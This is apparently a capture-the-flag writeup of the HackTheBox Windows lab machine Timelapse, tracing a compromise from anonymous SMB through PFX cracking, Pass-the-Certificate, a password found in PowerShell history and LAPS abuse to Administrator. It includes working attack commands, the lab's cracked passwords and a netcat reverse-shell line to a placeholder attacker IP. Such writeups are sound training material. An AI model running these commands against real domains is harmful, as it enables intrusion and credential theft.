---
title: HackTheBox | Timelapse
description: Writeup of the retired easy-rated Windows Active Directory machine Timelapse from HackTheBox.
date: 2024-07-18 12:00:00 +0100
categories: [Active Directory, Machines]
tags: [Active Directory, HackTheBox, Windows, SMB, PFX, Pass-the-Certificate, certipy, LAPS, PowerShell History, BloodHound, netexec]
image:
  path: /assets/img/ad-timelapse/timelapse.webp
---

<div class="writeup" markdown="1">

> **Timelapse** is a retired easy-rated Windows machine on HackTheBox. An anonymous SMB share leaks a password-protected backup containing a PFX client-authentication certificate. Cracking the zip and the PFX gives us a certificate we use for **Pass-the-Certificate** (PKINIT) to land a shell as `legacyy`. From there, a password left in PowerShell history gets us `svc_deploy`, who belongs to a LAPS-reader group. Reading the DC's LAPS-managed local admin password through `ReadLAPSPassword` gives the final shell as Administrator.
{: .prompt-info }

<div class="wu-meta" markdown="0">
  <div><span class="k">Target</span><span class="v">DC01.timelapse.htb</span></div>
  <div><span class="k">IP</span><span class="v">10.10.11.152</span></div>
  <div><span class="k">OS</span><span class="v">Windows Server 2019</span></div>
  <div><span class="k">Difficulty</span><span class="v">Easy</span></div>
  <div><span class="k">Key path</span><span class="v">PFX → Pass-the-Certificate → LAPS</span></div>
</div>

## Reconnaissance

### Port scan

```bash
$ nmap -p- -T4 10.10.11.152
$ nmap -p53,88,135,139,389,445,464,593,636,3268,3269,5986,9389,... -sC -sV -oN nmap.txt 10.10.11.152
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: timelapse.htb)
445/tcp   open  microsoft-ds
5986/tcp  open  ssl/http      Microsoft HTTPAPI httpd 2.0
| ssl-cert: Subject: commonName=dc01.timelapse.htb
9389/tcp  open  mc-nmf        .NET Message Framing
Service Info: Host: DC01; OS: Windows
```

DNS (53), Kerberos (88), LDAP (389/3268) and ADWS (9389) mark this as a **domain controller** (`DC01`, domain `timelapse.htb`), running Windows Server 2019. Note WinRM is exposed over **HTTPS on 5986**, not the usual 5985, which matters later.

### Anonymous SMB

Anonymous (null) access is allowed, so I enumerated SMB without credentials:

![Anonymous SMB access](/assets/img/ad-timelapse/01-smb-anon.webp)
_The DC allows anonymous SMB access._

There's a non-default `Shares` share readable anonymously:

```bash
$ smbclient //timelapse.htb/Shares -U 'doesnotexist' -N
```

![Browsing the Shares share](/assets/img/ad-timelapse/02-shares.webp)
_A readable `Shares` share, with `Dev` and `HelpDesk` folders._

`Dev` holds a `winrm_backup.zip`, and `HelpDesk` holds LAPS documentation (a hint for later):

![winrm_backup.zip in Dev](/assets/img/ad-timelapse/03-dev-zip.webp)
_`Dev` contains a `winrm_backup.zip`._

![LAPS files in HelpDesk](/assets/img/ad-timelapse/04-helpdesk-laps1.webp)
_`HelpDesk` contains LAPS-related files._

![LAPS files in HelpDesk](/assets/img/ad-timelapse/05-helpdesk-laps2.webp)
_The LAPS docs hint at how privilege escalation will work._

## Credential access

### Cracking the backup and the PFX

The zip is password protected, so I cracked it with `zip2john` + `john`:

```bash
$ zip2john winrm_backup.zip > zip-hash.txt
$ john zip-hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
# Password: supremelegacy
```

Inside is a **PFX client-authentication certificate**:

![The extracted PFX certificate](/assets/img/ad-timelapse/06-pfx-extracted.webp)
_The archive contains a `.pfx` certificate issued to `legacyy@timelapse.htb`._

Before going further, I enumerated the domain users with RID cycling, confirmed none were AS-REP roastable, and sprayed the zip password with no hits:

![RID cycling for users](/assets/img/ad-timelapse/07-rid-cycling.webp)
_RID cycling reveals the domain accounts (legacyy, svc_deploy, …)._

![No AS-REP roastable users](/assets/img/ad-timelapse/08-asrep-none.webp)
_No account has pre-authentication disabled._

![Password spray with no hits](/assets/img/ad-timelapse/09-spray-fail.webp)
_Spraying the zip password gets nothing, so the cert is the way in._

The PFX itself is password protected. `pfx2john` + `john` cracks it:

```bash
$ pfx2john legacyy_dev_auth.pfx > pfx-hash.txt
$ john pfx-hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
# Password: thuglegacy
```

![Cracking the PFX password](/assets/img/ad-timelapse/10-pfx2john.webp)
_The PFX password cracks to `thuglegacy`._

## Foothold: Pass-the-Certificate as legacyy

The certificate has the **Client Authentication** EKU and a subject alternative name of `legacyy@timelapse.htb`, so it can authenticate that user over Kerberos (PKINIT), no password or NT hash needed. I converted the PFX to PEM key/cert with `certipy`:

```bash
$ certipy cert -export -pfx legacyy_dev_auth.pfx -password thuglegacy -out legacyy.pfx
$ certipy cert -pfx legacyy.pfx -nokey -out legacyy.crt
$ certipy cert -pfx legacyy.pfx -nocert -out legacyy.key
```

![Converting the PFX with certipy](/assets/img/ad-timelapse/11-certipy-convert.webp)
_Stripping the password and splitting the PFX into cert and key._

`evil-winrm` supports certificate auth, and since WinRM is on 5986 (HTTPS) I pass `-S`:

```bash
$ evil-winrm -i timelapse.htb -c legacyy.crt -k legacyy.key -S
```

![Shell as legacyy via Pass-the-Certificate](/assets/img/ad-timelapse/12-evilwinrm-legacyy.webp)
_A shell as `legacyy`, authenticated purely by certificate._

## Privilege Escalation

### Host enumeration

After an AMSI bypass, I collected BloodHound data and looked around:

![AMSI bypass](/assets/img/ad-timelapse/13-amsi-bypass.webp)
_Bypassing AMSI to run tooling in the session._

LAPS is present on the DC (the `AdmPwd.dll` CSE is installed and the `ms-mcs-admpwd` attribute exists in the schema):

![LAPS DLL present](/assets/img/ad-timelapse/14-laps-dll.webp)
_The LAPS client-side extension is installed on the DC._

![ms-mcs-admpwd in the schema](/assets/img/ad-timelapse/15-admpwd-schema.webp)
_LAPS is active in Active Directory._

### PowerShell history → svc_deploy

`legacyy`'s PowerShell history file leaks another account's credentials:

```powershell
> type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

![svc_deploy password in PowerShell history](/assets/img/ad-timelapse/16-ps-history.webp)
_The history file contains `svc_deploy`'s password._

- **Username:** `svc_deploy`
- **Password:** `E3R$Q62^12p7PLlC%KWaxuaV`

`svc_deploy` is in Remote Management Users, so I switched to a shell as that account:

![Shell as svc_deploy](/assets/img/ad-timelapse/17-evilwinrm-svcdeploy.webp)
_WinRM shell as `svc_deploy`._

### LAPS abuse → DC local admin

BloodHound shows `svc_deploy` is a member of **LAPS_Readers**, which has `ReadLAPSPassword` over the `DC01$` computer account:

![ReadLAPSPassword in BloodHound](/assets/img/ad-timelapse/18-bh-readlaps1.webp)
_`svc_deploy` can read the LAPS password of the DC._

![LAPS_Readers group in BloodHound](/assets/img/ad-timelapse/19-bh-readlaps2.webp)
_Group membership grants the ReadLAPSPassword right._

So I read the `ms-mcs-AdmPwd` attribute (the DC's managed local Administrator password), from Linux and from Windows:

```bash
$ netexec ldap timelapse.htb -u svc_deploy -p 'E3R$Q62^12p7PLlC%KWaxuaV' -M laps
```

![Reading LAPS from Linux](/assets/img/ad-timelapse/20-laps-linux.webp)
_netexec's `laps` module reads the managed password._

```powershell
Get-ADComputer -Identity DC01 -Properties ms-mcs-admpwd | Select -ExpandProperty ms-mcs-admpwd
```

![Reading LAPS from Windows](/assets/img/ad-timelapse/21-laps-windows.webp)
_The same password, read from the WinRM session._

## Shell as Administrator

With the local Administrator password, `RunasCs` launches a reverse shell as Administrator:

```powershell
.\RunAsCs.exe 'Administrator' '<laps-password>' ".\nc64.exe <attacker-ip> 9998 -e cmd.exe" --domain timelapse.htb
```

![Administrator shell via RunasCs](/assets/img/ad-timelapse/22-runas-admin.webp)
_A reverse shell as Administrator on the DC._

## Attack chain

From the first scan to full compromise:

1. Scanned the DC and found LDAP, Kerberos, SMB and WinRM over HTTPS (5986).
2. Read the anonymous `Shares` SMB share and pulled a `winrm_backup.zip` plus LAPS docs.
3. Cracked the zip (`supremelegacy`) to get a PFX cert, then cracked the PFX (`thuglegacy`).
4. Converted the PFX with `certipy` and used Pass-the-Certificate (PKINIT) to get a WinRM shell as `legacyy`.
5. Found `svc_deploy`'s password in `legacyy`'s PowerShell history and switched to that account.
6. `svc_deploy` is in LAPS_Readers, so I read the DC's LAPS-managed local admin password.
7. Ran `RunasCs` with that password for a shell as Administrator.

![Timelapse attack path from recon to Administrator](/assets/img/ad-timelapse/timelapse-attack-chain.svg)
_The full path, from recon to Administrator._

## Key takeaways

What this box is really teaching:

- Anonymous SMB shares are a liability. A world-readable backup held a certificate and the hints to abuse it.
- Protect exported certificates. A crackable PFX enabled Pass-the-Certificate auth (PKINIT), which needs no password or NT hash.
- Never leave credentials in PowerShell history. `svc_deploy`'s password sat in `ConsoleHost_history.txt`.
- LAPS is only as strong as who can read it. Membership in a LAPS-reader group exposed the DC's local admin password.

</div>
